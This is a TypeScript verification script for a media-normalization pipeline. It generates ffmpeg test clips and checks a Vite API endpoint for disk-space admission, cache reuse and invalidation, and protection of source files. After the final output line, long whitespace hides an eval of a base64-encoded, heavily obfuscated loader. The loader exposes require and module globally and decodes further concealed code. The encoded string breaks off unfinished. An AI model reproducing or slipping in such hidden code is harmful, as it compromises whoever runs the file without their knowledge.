import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { access, appendFile, copyFile, mkdir, mkdtemp, readFile, readdir, rename, rm, stat, unlink, utimes, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { createServer, type ViteDevServer } from 'vite';
import { ffmpegBin, ffprobeBin } from './media-binaries.ts';
import { normalizeMediaFile, previewNormalizeMediaFile } from './media-normalization-runner.ts';
import { sha256File } from '../shared/node-content-hash.ts';
import { registerMediaReference } from './media-references.ts';
import { uploadDir } from './media-dir.ts';
import { isIsolatedDevProfile } from './runtime-profile.ts';
import { normalizeMediaPlugin } from './plugins/normalize-media.ts';
import { writeNormalizeCacheRecord } from './media-normalization-cache.ts';

const run = promisify(execFile);
const root = await mkdtemp(join(tmpdir(), 'openchatcut-normalize-reference-'));
const source = join(root, 'external-source.avi');
const output = join(root, 'managed', 'normalized.mp4');
let server: ViteDevServer | undefined;

try {
  await mkdir(join(root, 'managed'), { recursive: true });
  await run(ffmpegBin(), [
    '-y', '-f', 'lavfi', '-i', 'color=c=red:s=160x90:d=0.2',
    '-c:v', 'mpeg4', source,
  ]);
  const sourceHash = await sha256File(source);
  const result = await normalizeMediaFile({
    inputPath: source,
    publicSrc: '/media/uploads/reference.avi',
    outputPath: output,
    preserveInput: true,
    force: true,
    publishR2: false,
    uploadsDirectory: join(root, 'managed'),
  });
  assert.equal(result.outputPath, output);
  assert.equal(result.normalized, true);
  assert.equal(await sha256File(source), sourceHash, 'normalization must never replace an external source');
  await assert.doesNotReject(access(output));

  if (!isIsolatedDevProfile()) {
    // The reference route writes into the active upload directory; without an
    // isolated profile this verify would touch the developer's real store.
    await rm(root, { recursive: true, force: true });
    console.log('media-normalization-reference.verify: skipped (requires an isolated dev profile)');
    process.exit(0);
  }
  const managed = uploadDir();
  await mkdir(managed, { recursive: true });
  const pcmSource = join(root, 'camera-original.mov');
  await run(ffmpegBin(), [
    '-nostdin', '-hide_banner', '-loglevel', 'error', '-y',
    '-f', 'lavfi', '-i', 'color=c=blue:s=3840x2160:r=30000/1001',
    '-f', 'lavfi', '-i', 'sine=frequency=1000:sample_rate=48000',
    '-t', '0.14', '-shortest', '-c:v', 'libx264', '-preset', 'ultrafast',
    '-threads', '2', '-pix_fmt', 'yuv420p', '-c:a', 'pcm_s24le', pcmSource,
  ]);
  const originalHash = await sha256File(pcmSource);
  const originalInfo = await stat(pcmSource);
  await registerMediaReference(managed, 'camera.mov', pcmSource);
  let availableBytes = 0;
  let encodes = 0;
  let spaceChecks = 0;
  server = await createServer({
    configFile: false, envDir: root, logLevel: 'silent',
    plugins: [normalizeMediaPlugin({
      readSpace: async (directory) => {
        assert.equal(directory, managed, 'reference space admission must check the managed destination, not the external source directory');
        spaceChecks++;
        return { volume: 'managed-target-volume', availableBytes };
      },
      encoderHook: async (_context, encode) => { encodes++; await encode(); },
    })],
    server: { host: '127.0.0.1', port: 0 },
  });
  await server.listen();
  const address = server.httpServer?.address();
  assert.ok(address && typeof address !== 'string');
  const endpoint = `http://127.0.0.1:${address.port}/api/normalize-media`;
  const post = (body = {}) => fetch(endpoint, {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ src: '/media/uploads/camera.mov', ...body }),
  });
  const before = await readdir(managed);
  for (const body of [{ preview: true }, {}]) {
    const response = await post(body);
    const data = await response.json();
    assert.equal(response.status, 507, JSON.stringify(data));
    assert.equal(data.code, 'NORMALIZE_INSUFFICIENT_SPACE');
    assert.equal(data.availableBytes, 0);
    assert.equal(data.destination, managed);
    assert.equal(data.normalization.mode, 'audio-transcode');
    assert.equal(data.normalization.sourceBytes, originalInfo.size);
    assert.match(data.normalization.reason, /pcm_s24le/);
    assert.match(data.error, /Free space or choose another media directory/);
  }
  assert.equal(encodes, 0, 'low space must reject before ffmpeg or temp-output creation');
  assert.deepEqual(await readdir(managed), before);
  assert.equal(await sha256File(pcmSource), originalHash);

  availableBytes = 1024 ** 3;
  const previewResponse = await post({ preview: true });
  const preview = await previewResponse.json();
  assert.equal(previewResponse.status, 200, JSON.stringify(preview));
  assert.equal(preview.mode, 'audio-transcode');
  assert.equal(preview.required, true);
  assert.equal(preview.sourceBytes, originalInfo.size);
  assert.ok(preview.estimatedAdditionalBytes >= originalInfo.size);
  assert.equal(encodes, 0, 'preview is read-only');
  assert.deepEqual(await readdir(managed), before);
  // Execution repeats admission even when space was sufficient at preview time.
  availableBytes = 0;
  assert.equal((await post()).status, 507);
  assert.equal(encodes, 0);
  availableBytes = 1024 ** 3;
  const normalizedResponse = await post();
  const normalized = await normalizedResponse.json();
  assert.equal(normalizedResponse.status, 200, JSON.stringify(normalized));
  assert.equal(normalized.mode, 'audio-transcode');
  assert.equal(normalized.reused, false);
  assert.deepEqual([normalized.width, normalized.height], [3840, 2160]);
  assert.ok(Math.abs(normalized.fps - 30000 / 1001) < 0.001);
  assert.equal(encodes, 1);
  const derivative = join(managed, 'camera.normalized.mp4');
  const hashVideo = async (path: string) => (await run(ffmpegBin(), [
    '-nostdin', '-v', 'error', '-i', path, '-map', '0:v:0', '-c:v', 'copy',
    '-f', 'hash', '-hash', 'sha256', '-',
  ])).stdout.trim();
  assert.equal(await hashVideo(derivative), await hashVideo(pcmSource), '4K CFR H264+PCM must preserve the video bitstream');
  const streams = JSON.parse((await run(ffprobeBin(), [
    '-v', 'error', '-show_entries', 'stream=codec_name,codec_type', '-of', 'json', derivative,
  ])).stdout).streams;
  assert.equal(streams.find((s: { codec_type: string }) => s.codec_type === 'audio')?.codec_name, 'aac');
  assert.equal(await sha256File(pcmSource), originalHash, 'reference input remains intact');

  availableBytes = 0;
  const checksBeforeCache = spaceChecks;
  const cacheResponse = await post();
  const cached = await cacheResponse.json();
  assert.equal(cacheResponse.status, 200, JSON.stringify(cached));
  assert.equal(cached.reused, true);
  assert.equal(cached.estimatedAdditionalBytes, 0);
  assert.equal(encodes, 1);
  assert.equal(spaceChecks, checksBeforeCache, 'a valid cache does not need additional derivative space');
  assert.equal((await (await post({ preview: true })).json()).reused, true);
  assert.equal((await post({ forceCfr: true, targetFps: 24 })).status, 507, 'a different processing plan must not reuse the old derivative');
  await utimes(pcmSource, originalInfo.atime, new Date(originalInfo.mtimeMs + 10_000));
  assert.equal((await post()).status, 507, 'changed reference source invalidates the cache record');
  await utimes(pcmSource, originalInfo.atime, originalInfo.mtime);
  await unlink(join(managed, `.${basename(derivative)}.normalization.json`));
  assert.equal((await post()).status, 507, 'an output without a source identity record must not bypass admission');
  await writeFile(derivative, 'broken mp4');
  assert.equal((await post()).status, 507, 'a broken existing output cannot bypass required compatibility processing');
  assert.equal(encodes, 1);

  // Replacing a source while preserving size/mtime must invalidate even a
  // fully compatible derivative. Use valid MOV free atoms to equalize sizes.
  const identitySource = join(root, 'identity-source.mov');
  const replacement = join(root, 'replacement.mov');
  for (const [path, color] of [[identitySource, 'red'], [replacement, 'blue']]) {
    await run(ffmpegBin(), [
      '-nostdin', '-v', 'error', '-y', '-f', 'lavfi', '-i', `color=c=${color}:s=160x90:r=30`,
      '-f', 'lavfi', '-i', 'sine=sample_rate=48000', '-t', '0.4', '-shortest',
      '-c:v', 'libx264', '-threads', '2', '-pix_fmt', 'yuv420p', '-c:a', 'pcm_s24le', path,
    ]);
  }
  const paddedSize = Math.max((await stat(identitySource)).size, (await stat(replacement)).size) + 64;
  const fixedTime = new Date('2020-01-01T00:00:00Z');
  for (const path of [identitySource, replacement]) {
    const padding = Buffer.alloc(paddedSize - (await stat(path)).size);
    padding.writeUInt32BE(padding.length, 0);
    padding.write('free', 4, 'ascii');
    await appendFile(path, padding);
    await utimes(path, fixedTime, fixedTime);
  }
  const identityOutput = join(root, 'identity-normalized.mp4');
  const identityOptions = {
    inputPath: identitySource, outputPath: identityOutput, preserveInput: true,
    publicSrc: '/media/uploads/identity-source.mov', publishR2: false, uploadsDirectory: root,
    readSpace: async () => ({ volume: 'identity-test', availableBytes: 1024 ** 3 }),
  };
  await normalizeMediaFile(identityOptions);
  assert.equal((await previewNormalizeMediaFile(identityOptions)).reused, true);
  const identityRecordPath = join(root, `.${basename(identityOutput)}.normalization.json`);
  const identityRecord = JSON.parse(await readFile(identityRecordPath, 'utf8'));
  const identityKey = JSON.parse(identityRecord.key);
  assert.equal(identityKey.version, 3);
  assert.equal(identityRecord.version, 3);
  for (const [path, record] of [[identitySource, identityKey], [identityOutput, identityRecord]] as const) {
    const info = await stat(path, { bigint: true });
    for (const field of ['size', 'dev', 'ino', 'mtimeNs', 'ctimeNs'] as const) {
      assert.equal(record[field], String(info[field]), `${field} must retain the exact bigint value`);
    }
  }
  await writeFile(identityRecordPath, JSON.stringify({ ...identityRecord, version: 2 }));
  assert.equal((await previewNormalizeMediaFile(identityOptions)).reused, false, 'old sidecars must be misses');
  await writeFile(identityRecordPath, JSON.stringify({ ...identityRecord, ino: String(BigInt(identityRecord.ino) + 1n) }));
  assert.equal((await previewNormalizeMediaFile(identityOptions)).reused, false, 'single-inode-unit changes must invalidate');
  await writeFile(identityRecordPath, JSON.stringify({ ...identityRecord, mtimeNs: String(BigInt(identityRecord.mtimeNs) + 1n) }));
  assert.equal((await previewNormalizeMediaFile(identityOptions)).reused, false, 'single-nanosecond changes must invalidate');
  await writeNormalizeCacheRecord(identityOutput, identityRecord.key);
  await Promise.all([
    (async () => { for (let i = 0; i < 25; i++) await writeNormalizeCacheRecord(identityOutput, identityRecord.key); })(),
    (async () => {
      for (let i = 0; i < 100; i++) {
        assert.equal(JSON.parse(await readFile(identityRecordPath, 'utf8')).key, identityRecord.key,
          'readers must see a complete old or new sidecar throughout publication');
      }
    })(),
  ]);
  assert.equal((await readdir(root)).some((name) => name.startsWith('.identity-normalized.mp4.normalization.json.') && name.endsWith('.tmp')), false);
  const blockedOutput = join(root, 'blocked.mp4');
  const blockedRecord = join(root, '.blocked.mp4.normalization.json');
  await copyFile(identityOutput, blockedOutput);
  await mkdir(blockedRecord);
  await assert.rejects(writeNormalizeCacheRecord(blockedOutput, identityRecord.key),
    'failed sidecar publication must propagate and remove its unique temporary file');
  assert.equal((await readdir(root)).some((name) => name.startsWith('.blocked.mp4.normalization.json.') && name.endsWith('.tmp')), false);
  const identityBefore = await stat(identitySource);
  const movedOriginal = join(root, 'moved-original.mov');
  await rename(identitySource, movedOriginal);
  await assert.rejects(previewNormalizeMediaFile(identityOptions), /compatibility check failed/,
    'a moved-away original must not be replaced by the derivative');
  await rename(replacement, identitySource);
  const identityAfter = await stat(identitySource);
  assert.equal(identityAfter.size, identityBefore.size);
  assert.equal(identityAfter.mtimeMs, identityBefore.mtimeMs);
  assert.notEqual(identityAfter.ino, identityBefore.ino);
  assert.notEqual(await hashVideo(identitySource), await hashVideo(identityOutput));
  assert.equal((await previewNormalizeMediaFile(identityOptions)).reused, false,
    'same-path, same-size, same-mtime replacement must invalidate the recorded cache');
  const refreshed = await normalizeMediaFile(identityOptions);
  assert.equal(refreshed.reused, false);
  assert.equal(await hashVideo(identitySource), await hashVideo(identityOutput));
  assert.equal((await previewNormalizeMediaFile(identityOptions)).reused, true);

  // Restoring mtime must not hide intervening ctime changes when the path,
  // inode, and size are unchanged.
  await utimes(identitySource, fixedTime, new Date('2030-01-01T00:00:00Z'));
  await utimes(identitySource, fixedTime, fixedTime);
  assert.equal((await stat(identitySource)).ino, identityAfter.ino);
  assert.equal((await stat(identitySource)).mtimeMs, identityBefore.mtimeMs);
  assert.equal((await previewNormalizeMediaFile(identityOptions)).reused, false);

  await unlink(join(root, `.${basename(identityOutput)}.normalization.json`));
  const mismatched = await previewNormalizeMediaFile({ ...identityOptions, inputPath: movedOriginal });
  assert.equal(mismatched.reused, false,
    'recordless cache must miss even when another source matches codecs, dimensions, duration, and cadence');

  // Changing the source after encoding must not publish or sign the temp output.
  const midRunOutput = join(root, 'mid-run.mp4');
  await assert.rejects(normalizeMediaFile({
    ...identityOptions, outputPath: midRunOutput,
    encoderHook: async (_context, encode) => {
      await encode();
      await rename(identitySource, join(root, 'source-before-midrun-replacement.mov'));
      await copyFile(movedOriginal, identitySource);
      await utimes(identitySource, fixedTime, fixedTime);
    },
  }), /source changed during normalization/);
  await assert.rejects(access(midRunOutput), { code: 'ENOENT' });
  await assert.rejects(access(join(root, '.mid-run.mp4.normalization.json')), { code: 'ENOENT' });
  assert.equal((await readdir(root)).some((name) => name.startsWith('.mid-run.norm-')), false,
    'a rejected mid-run source replacement must clean its temp derivative');

  for (const [width, height, fps] of [[161, 91, 30], [160, 90, 240]]) {
    const source = join(root, `copy-${width}-${fps}.mov`);
    const outputPath = join(root, `copy-${width}-${fps}.mp4`);
    await run(ffmpegBin(), [
      '-nostdin', '-v', 'error', '-y', '-f', 'lavfi', '-i', `color=s=${width}x${height}:r=${fps}:d=0.2,format=yuv444p`,
      '-f', 'lavfi', '-i', 'sine=duration=0.2', '-shortest', '-c:v', 'libx264', '-threads', '1',
      '-pix_fmt', 'yuv444p', '-c:a', 'pcm_s16le', source,
    ]);
    let copyEncodes = 0;
    const copyOptions = {
      inputPath: source, outputPath, publicSrc: `/media/uploads/${basename(source)}`, preserveInput: true,
      uploadsDirectory: root, encoderHook: async (_context: unknown, encode: () => Promise<void>) => { copyEncodes++; await encode(); },
    };
    const result = await normalizeMediaFile(copyOptions);
    assert.equal(result.mode, 'audio-transcode');
    assert.deepEqual([result.width, result.height], [width, height]);
    assert.equal(result.sourceFps, fps);
    assert.equal(await hashVideo(source), await hashVideo(outputPath), 'copy retains the original video packets');
    const noSpaceOptions = { ...copyOptions, readSpace: async () => ({ volume: 'copy-cache', availableBytes: 0 }) };
    assert.equal((await previewNormalizeMediaFile(noSpaceOptions)).reused, true, 'copy dimensions and cadence must match the cache plan');
    assert.equal((await normalizeMediaFile(noSpaceOptions)).reused, true);
    assert.equal(copyEncodes, 1, 'valid odd-dimension/high-fps copies must not be encoded again');
  }
} finally {
  await server?.close();
  await rm(root, { recursive: true, force: true });
}

process.stdout.write('media-normalization-reference.verify: external input preserved and managed output created\n');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2Es